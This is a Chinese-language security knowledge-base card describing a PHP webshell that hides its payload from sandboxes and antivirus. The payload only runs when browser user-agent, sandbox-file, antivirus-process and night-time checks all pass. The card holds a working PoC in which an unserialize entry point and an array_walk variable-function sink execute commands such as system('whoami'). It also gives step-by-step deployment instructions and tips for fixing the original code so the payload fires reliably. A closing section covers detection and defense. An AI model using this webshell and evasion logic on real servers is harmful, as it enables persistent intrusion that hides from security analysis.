---
id: web-php-rce-php-webshell-multi-condition-environment-gating
title: PHP 免杀 Webshell 多条件环境门控：UA/沙箱特征/杀软进程/时间窗全部满足才执行载荷，分析环境只看到 Access denied
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-multi-condition-environment-gating
tags:
- php
- webshell
- evasion
- sandbox-detection
- environment-gating
- av-bypass
- waf
- user-agent
- time-window
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1055
  verified_at: '2026-12-10T23:23:42+08:00'
  notes: 已对照原文与全部9张图核对：array_walk变量函数sink、该题链（__destruct→__toString→__call→__toString→__invoke→__get→array_walk，含md5(md5())==666分支）、UA门控（图05 Firefox UA抓包/图06去UA后Access denied）、时间窗门控（图07 20:06/图08拒绝/图09夜间成功）与卡一致。验证中修正边界描述：function_exists/extension_loaded数组项因is_string($indicator)恒真只走file_exists分支、elseif不可达而永不被检查（原卡误写为被当函数名逐个检查）；/etc/hostname恒真导致Linux恒不执行的原判断保留。confidence=medium合理（沙箱/杀软门控无截图验证且实现有误）。dedup最近邻environment-differential-evasion/remote-http-payload-sandbox-evasion等机制不同，非同一利用链；无来源作者URL泄漏，原文未标组件版本
url: /docs/web/php/rce/web-php-rce-php-webshell-multi-condition-environment-gating/
draft: false
kb_aliases:
- 多条件触发 webshell
- 环境判断免杀
- 沙箱检测免杀
- UA 门控 webshell
- 时间窗木马
- 条件触发马
---

## 一句话结论

在 PHP Webshell 的执行入口前串联多个环境判断——浏览器 UA、沙箱特征文件/禁用函数/扩展、杀软进程列表、当前时间段——只有全部条件满足时才触发反序列化或命令执行；云沙箱与动态查杀通常在不满足条件的环境里运行，只能看到统一的 "Access denied" 或高亮源码，从而降低动态查杀命中率与人工分析价值。

## 原理

- **免杀不止静态对抗**：除了隐藏 `eval`/`system` 等函数名，还可以让载荷在“分析环境”里根本不执行。沙箱、查杀引擎与真实受害主机在 UA、系统文件、进程列表、时间等维度存在差异，可作为门控条件。
- **四类典型条件**（文中示例）：
  - `isBrowser()`：检查 `HTTP_USER_AGENT` 是否含 Mozilla/Chrome/Safari/Firefox/Edge/Opera 等关键词，过滤掉不带浏览器 UA 的扫描器请求；
  - `isSandbox()`：检查沙箱特征文件（如 `/etc/hostname`、`/home/sandbox`）、被禁用函数（`exec`/`system`/`shell_exec`）、异常扩展（`suhosin`/`runkit`）；
  - `isAntivirusScan()`：在 Windows 用 `tasklist`、Linux/macOS 用 `ps aux` 枚举进程，匹配 360、火绒、Defender 等杀软进程名；
  - `isWithinTimeRange()`：用 `date('H')` 限定只在 22:00–6:00 等非工作时段执行，配合“朝九晚五”的作息，在用户下班后再激活。
- **载荷入口与 sink**：入口用 `unserialize($_GET['cmd'])`（或 eval 类入口）承载一条 POP 链，链尾用 `array_walk($this, function($v,$k){ $k($v); })` 把对象属性名当函数、属性值当参数调用（如属性 `system="whoami"` 即执行 `system("whoami")`），源码中不出现 `system(` 字面量；文中的链为 `__destruct → __toString → __call → __toString → __invoke → __get → array_walk`，并带一个 `md5(md5($x)) == 666` 的条件分支。
- **为什么成立**：动态沙箱与自动扫描器往往不携带真实浏览器会话、不具备目标主机的进程与文件特征、也不在特定时间窗运行；条件不满足时载荷不执行，沙箱只能记录“无害”行为，静态扫描也看不到敏感函数组合。攻击者在真实环境中满足条件即可执行。
- **边界与陷阱**：条件本身可被分析者伪造（改 UA、调时间、构造环境），门控只提高分析成本；文中组合代码存在实现问题——`/etc/hostname` 只判断“存在”（多数 Linux 恒为真）、`function_exists`/`extension_loaded` 数组项因 `is_string($indicator)` 恒真而只走 `file_exists` 分支、实际永远不会被检查（`elseif (is_array($value))` 不可达），照抄会导致载荷在 Linux 上恒不执行，实际使用需改为文件内容匹配、正确调用 `extension_loaded` 等。

## 触发条件

- 目标 PHP 环境可执行落地的 Webshell（`unserialize`/`eval` 可用，或存在可触发反序列化的入口）。
- 攻击者能控制或预测门控条件：受害者用浏览器访问、目标无沙箱特征文件/无杀软进程/处于指定时间段。
- 分析者未按真实条件构造请求（浏览器 UA、目标时区时间、环境特征），否则门控可被绕过。

## 利用步骤

1. 选择门控维度并实现检查函数：UA 关键词、沙箱特征文件与函数/扩展、杀软进程列表、时间窗。
2. 将门控与载荷入口组合：仅当全部条件通过时执行 `unserialize($_GET['cmd'])` 或 `eval`，否则输出统一拒绝文案（如 "Access denied"），避免泄露判断逻辑。
3. 载荷本体使用间接调用链隐藏 sink（如 `array_walk` 变量函数、冷门回调函数），减少静态敏感词。
4. 上传/写入后在真实环境验证执行；再用缺失浏览器 UA、非时间窗的请求验证门控确实拦截（文中演示：去掉 Firefox UA 特征后返回 Access denied；20:06 时返回拒绝，改为夜间时间后成功执行）。
5. 分析者复现时逐项伪造条件（浏览器 UA、非沙箱环境、目标时区时间）才能触发载荷。

## PoC

门控 + array_walk sink 的最小结构示意：

```php
<?php
function isBrowser() {
    $ua = $_SERVER['HTTP_USER_AGENT'] ?? '';
    foreach (['Mozilla','Chrome','Safari','Firefox','Edge','Opera'] as $k) {
        if (stripos($ua, $k) !== false) return true;
    }
    return false;
}

function isWithinTimeRange() {
    $h = (int)date('H');
    return ($h >= 22 || $h < 6);   // 仅在 22:00–6:00 触发
}

class Sink {
    public $system = "whoami";     // 属性名当函数、属性值当参数
    public function run() {
        array_walk($this, function ($value, $key) {
            $key($value);          // 等价 system("whoami")
        });
    }
}

if (isset($_GET['cmd'])) {
    if (isBrowser() && isWithinTimeRange()) {
        unserialize($_GET['cmd']); // 或直接调用 Sink::run()
    } else {
        echo "Access denied. This feature is not available in the current environment or time.";
    }
} else {
    highlight_file(__FILE__);
}
```

沙箱/杀软进程门控可参照同样模式追加，但需修正文中示例的判断逻辑（文件内容而非存在性、正确使用 `extension_loaded`）。

## 变体与关联

- 门控维度变体：UA/Referer/Cookie 特征、IP 段或地理、特定文件存在、进程列表、时间窗、请求频率等；可组合成“多条件 AND”。
- sink 变体：`array_walk` 变量函数、`array_uintersect_uassoc` 比较器、`create_function`/`$GLOBALS` 间接调用等，见 [[web-php-rce-webshell-obscure-callback-uintersect]]。
- 载荷载体变体：`unserialize` POP 链（魔术方法链到变量函数 sink）、eval 型加密马、直接命令执行。
- 关联卡片：[[web-php-rce-webshell-remote-http-payload-sandbox-evasion]]（沙箱取不到远程 payload 的另一种“环境差异”利用）、[[web-php-rce-webshell-xml-parser-dynamic-call-av-bypass]]（函数名藏进 XML 的间接调用）、[[web-php-rce-php-webshell-aes-ecb-fake-waf-page-disguise]]（访问层伪装 WAF 页）。
- 边界：门控条件可被分析者伪造；它只降低自动化分析与沙箱的命中率，不改变 webshell 本身的检测面（文件内容、内存行为仍可被 RASP/行为检测发现）。

## 检测与防御

- **检测（文件）**：WebShell 文件中同时出现 UA 关键词判断、`tasklist`/`ps aux` 进程枚举、`date('H')` 时间判断与 `unserialize`/`eval`/变量函数调用的组合；拒绝文案与正常业务不符。
- **检测（访问）**：同一 URL 在带浏览器 UA 且特定时间返回执行结果、否则返回 Access denied；请求参数为序列化数据或加密 blob 却伪装成普通 GET。
- **防御**：RASP 与行为检测关注 `unserialize`/`eval`/变量函数调用的运行时行为，不依赖静态关键字；沙箱与人工分析时伪造常见浏览器 UA、覆盖时间与环境特征；文件完整性监控与上传目录不可执行策略。
